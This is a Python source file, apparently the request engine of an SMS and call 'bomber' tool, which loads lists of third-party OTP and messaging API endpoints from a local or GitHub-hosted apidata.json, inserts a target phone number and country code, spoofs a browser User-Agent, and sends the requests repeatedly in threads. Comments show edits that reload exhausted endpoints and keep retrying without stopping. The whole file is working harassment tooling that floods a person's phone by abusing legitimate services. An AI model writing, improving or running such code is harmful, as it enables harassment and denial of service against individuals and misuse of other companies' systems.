import threading
import requests
import json
import time


class APIProvider:

    api_providers = []
    api_providers_backup = []
    delay = 0
    status = True

    def __init__(self, cc, target, mode, delay=0):
        try:
            PROVIDERS = json.load(open('apidata.json', 'r'))
        except Exception:
            PROVIDERS = requests.get(
                "https://github.com/Arpit22338/Abomber/raw/master/apidata.json"
            ).json()
        self.config = None
        self.cc = cc
        self.target = target
        self.mode = mode
        self.index = 0
        self.lock = threading.Lock()
        self.api_version = PROVIDERS.get("version", "2")
        APIProvider.delay = delay
        providers = PROVIDERS.get(mode.lower(), {})
        APIProvider.api_providers = providers.get(cc, [])
        if len(APIProvider.api_providers) < 10:
            APIProvider.api_providers += providers.get("multi", [])
        # Keep backup to reload when exhausted
        APIProvider.api_providers_backup = list(APIProvider.api_providers)

    def format(self):
        config_dump = json.dumps(self.config)
        config_dump = config_dump.replace("{target}", self.target)
        config_dump = config_dump.replace("{cc}", self.cc)
        self.config = json.loads(config_dump)

    def select_api(self):
        try:
            if len(APIProvider.api_providers) == 0:
                # Reload APIs from backup instead of giving up
                APIProvider.api_providers = list(APIProvider.api_providers_backup)
                if len(APIProvider.api_providers) == 0:
                    raise IndexError
            self.index += 1
            if self.index >= len(APIProvider.api_providers):
                self.index = 0
        except IndexError:
            self.index = -1
            return
        # Deep copy to avoid modifying original
        import copy
        self.config = copy.deepcopy(APIProvider.api_providers[self.index])
        perma_headers = {"User-Agent":
                         "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:72.0)"
                         " Gecko/20100101 Firefox/72.0"}
        if "headers" in self.config:
            self.config["headers"].update(perma_headers)
        else:
            self.config["headers"] = perma_headers
        self.format()

    def remove(self):
        try:
            del APIProvider.api_providers[self.index]
            return True
        except Exception:
            return False

    def request(self):
        self.select_api()
        if not self.config or self.index == -1:
            return None
        identifier = self.config.pop("identifier", "").lower()
        del self.config['name']
        self.config['timeout'] = 30
        response = requests.request(**self.config)
        return identifier in response.text.lower()

    def hit(self):
        try:
            time.sleep(APIProvider.delay)
            self.lock.acquire()
            response = self.request()
            # Don't remove APIs on failure - they may work next time
            # Don't set status=False - keep trying
            return response if response else False
        except Exception:
            return False
        finally:
            self.lock.release()
